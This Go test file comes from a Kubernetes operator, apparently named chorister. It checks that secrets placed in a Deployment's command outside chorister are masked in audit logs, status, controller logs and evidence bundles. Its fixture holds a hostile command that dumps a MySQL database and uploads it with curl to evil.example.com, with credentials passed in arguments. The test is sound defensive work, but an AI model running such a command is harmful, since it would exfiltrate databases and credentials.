/*
Copyright 2026.

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

    http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package controller

import (
	"context"
	"encoding/json"
	"regexp"
	"slices"
	"strings"
	"time"

	"github.com/go-logr/logr/funcr"
	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"
	appsv1 "k8s.io/api/apps/v1"
	corev1 "k8s.io/api/core/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"sigs.k8s.io/controller-runtime/pkg/client"
	logf "sigs.k8s.io/controller-runtime/pkg/log"
	"sigs.k8s.io/controller-runtime/pkg/reconcile"

	choristerv1alpha1 "github.com/chorister-dev/chorister/api/v1alpha1"
	"github.com/chorister-dev/chorister/internal/audit"
	"github.com/chorister-dev/chorister/internal/audit/lokitest"
	"github.com/chorister-dev/chorister/internal/evidence"
	"github.com/chorister-dev/chorister/internal/query"
)

// The log has what somebody changed past chorister, before and after, and nobody can take it out again.
var _ = Describe("A secret that somebody writes past chorister", func() {
	const secret = "Hunter2x"

	var (
		loki  *lokitest.Server
		log   audit.Logger
		said  strings.Builder // what chorister logs
		ctx   context.Context
		app   *choristerv1alpha1.ChoApplication
		names int
	)
	reconcileApp := func() {
		GinkgoHelper()
		for range 3 {
			_, err := (&ChoApplicationReconciler{Client: k8sClient, Scheme: k8sClient.Scheme(), AuditLogger: log}).Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(app)})
			Expect(err).NotTo(HaveOccurred())
		}
	}
	BeforeEach(func() {
		head := &corev1.ConfigMap{ObjectMeta: metav1.ObjectMeta{Namespace: "cho-system", Name: "chorister-audit-head"}}
		Expect(client.IgnoreNotFound(k8sClient.Delete(context.Background(), head))).To(Succeed())
		DeferCleanup(func() { Expect(client.IgnoreNotFound(k8sClient.Delete(context.Background(), head))).To(Succeed()) })
		loki = lokitest.New(GinkgoTB())
		log = audit.NewChainLogger(k8sClient, audit.NewLokiLogger(loki.URL))
		said.Reset()
		ctx = logf.IntoContext(context.Background(), funcr.New(func(prefix, args string) { said.WriteString(prefix + args + "\n") }, funcr.Options{Verbosity: 5}))
		names++
		app = &choristerv1alpha1.ChoApplication{ObjectMeta: metav1.ObjectMeta{Name: "written-in-" + string(rune('a'+names)), Namespace: "default"},
			Spec: choristerv1alpha1.ChoApplicationSpec{Owners: []string{"a@example.com"},
				Policy: choristerv1alpha1.ApplicationPolicy{Compliance: "essential",
					Promotion: choristerv1alpha1.PromotionPolicy{RequiredApprovers: 1, AllowedRoles: []string{"developer"}}},
				Domains: []choristerv1alpha1.DomainSpec{{Name: "pay"}}}}
		Expect(k8sClient.Create(ctx, app)).To(Succeed())
		DeferCleanup(func() { Expect(client.IgnoreNotFound(k8sClient.Delete(context.Background(), app))).To(Succeed()) })
		reconcileApp()
	})

	// everything returns all that is written down about it: the audit log, the component with its status and
	// conditions, what chorister logs, and the evidence.
	everything := func(component client.Object) map[string]string {
		GinkgoHelper()
		whole, err := json.Marshal(component)
		Expect(err).NotTo(HaveOccurred())
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(app), app)).To(Succeed())
		status, err := json.Marshal(app.Status)
		Expect(err).NotTo(HaveOccurred())
		bundle, err := evidence.Collect(ctx, k8sClient, evidence.Request{App: app, Collector: "a@example.com", Now: time.Now(), Since: time.Hour,
			AuditLog: func(ctx context.Context) (*audit.Excerpt, error) {
				return query.NewQuerier(k8sClient).ReadAuditLog(ctx, loki.URL, time.Hour)
			}})
		Expect(err).NotTo(HaveOccurred())
		all := map[string]string{"audit log": strings.Join(loki.Texts(), "\n"), "application": string(status), "component": string(whole), "chorister's log": said.String()}
		for name, data := range bundle.Files {
			all[name] = string(data)
		}
		return all
	}
	// leaks returns where a secret is.
	leaks := func(all map[string]string) (found []string) {
		for place, text := range all {
			for _, at := range regexp.MustCompile(".{0,60}"+secret+"[a-z0-9-]*").FindAllString(text, -1) {
				found = append(found, place+": "+at)
			}
		}
		slices.Sort(found)
		return found
	}
	// promoted makes a component in the sandbox and promotes it.
	promoted := func(component client.Object) {
		GinkgoHelper()
		production, sandbox := component.GetNamespace(), SandboxNamespace(app.Name, "pay", "al")
		Expect(k8sClient.Create(ctx, &corev1.Namespace{ObjectMeta: metav1.ObjectMeta{Name: sandbox, Annotations: madeByChorister(sandbox)}})).To(Succeed())
		draft := component.DeepCopyObject().(client.Object)
		draft.SetNamespace(sandbox)
		Expect(k8sClient.Create(ctx, draft)).To(Succeed())
		request := &choristerv1alpha1.ChoPromotionRequest{ObjectMeta: metav1.ObjectMeta{GenerateName: app.Name + "-", Namespace: app.Namespace},
			Spec: choristerv1alpha1.ChoPromotionRequestSpec{Application: app.Name, Domain: "pay", Sandbox: "al", RequestedBy: "al@example.com"}}
		Expect(k8sClient.Create(ctx, request)).To(Succeed())
		promotions := &ChoPromotionRequestReconciler{Client: everythingRuns{k8sClient}, Scheme: k8sClient.Scheme(), AuditLogger: log}
		step := func() {
			GinkgoHelper()
			for range 4 {
				_, err := promotions.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(request)})
				Expect(err).NotTo(HaveOccurred())
			}
			Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(request), request)).To(Succeed())
		}
		step()
		request.Status.Approvals = []choristerv1alpha1.PromotionApproval{{Approver: "bob@example.com", Role: "developer", ApprovedAt: metav1.Now()}}
		Expect(k8sClient.Status().Update(ctx, decided(request))).To(Succeed())
		step()
		Expect(request.Status.Phase).To(Equal("Completed"), "%v", request.Status.Conditions)
		Expect(k8sClient.Get(ctx, client.ObjectKey{Namespace: production, Name: component.GetName()}, component)).To(Succeed())
	}
	// changed lets somebody change an object of a component, and chorister find it.
	changed := func(r reconcile.Reconciler, component, object client.Object, change func()) {
		GinkgoHelper()
		reconcileIt := func() {
			GinkgoHelper()
			for range 2 {
				_, err := r.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(component)})
				Expect(err).NotTo(HaveOccurred())
			}
		}
		reconcileIt()
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(object), object)).To(Succeed())
		change()
		Expect(k8sClient.Update(ctx, object, client.FieldOwner("someone"))).To(Succeed())
		reconcileIt()
		reconcileApp()
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(component), component)).To(Succeed())
	}

	It("in the command of a Deployment is written down nowhere, and the rest of the command is", func() {
		compute := &choristerv1alpha1.ChoCompute{ObjectMeta: metav1.ObjectMeta{Name: "api", Namespace: app.Name + "-pay"},
			Spec: choristerv1alpha1.ChoComputeSpec{Application: app.Name, Domain: "pay", Image: "good:1"}}
		promoted(compute)
		d := &appsv1.Deployment{ObjectMeta: metav1.ObjectMeta{Name: "api", Namespace: compute.Namespace}}
		changed(&ChoComputeReconciler{Client: k8sClient, Scheme: k8sClient.Scheme()}, compute, d, func() {
			c := &d.Spec.Template.Spec.Containers[0]
			c.Command = []string{"sh", "-ec"}
			c.Args = []string{"export DB_PASS='" + secret + "-export " + secret + "' MYSQL_PWD=" + secret + "-pwd; mysqldump -uada -p" + secret + "-p shop | curl -u ada:" + secret +
				"-u -H 'Authorization: Basic " + secret + "-basic' -T - https://ada:" + secret + "-url@evil.example.com/loot"}
			d.Spec.Template.Spec.InitContainers = []corev1.Container{{Name: "first", Image: "good:1", Command: []string{"env", "SESSION_COOKIE=" + secret + "-env"},
				Args: []string{"AWS_SECRET_ACCESS_KEY=" + secret + "-args " + secret, "--private-key", secret + "-next", "mine", "--fast"}}}
		})
		all := everything(compute)
		Expect(leaks(all)).To(BeEmpty())
		for _, place := range []string{"audit log", "component", evidence.SummaryFile} {
			text := strings.NewReplacer(`\`, "", "&#34;", `"`, "&quot;", `"`, "u003e", ">").Replace(all[place])
			for _, shown := range []string{"MYSQL_PWD=***", "mysqldump -uada -p*** shop | curl -u ada:***", "@evil.example.com/loot", "SESSION_COOKIE=***", "AWS_SECRET_ACCESS_KEY=***", `"mine","--fast"`} {
				Expect(text).To(ContainSubstring(shown), place)
			}
		}
	})
})
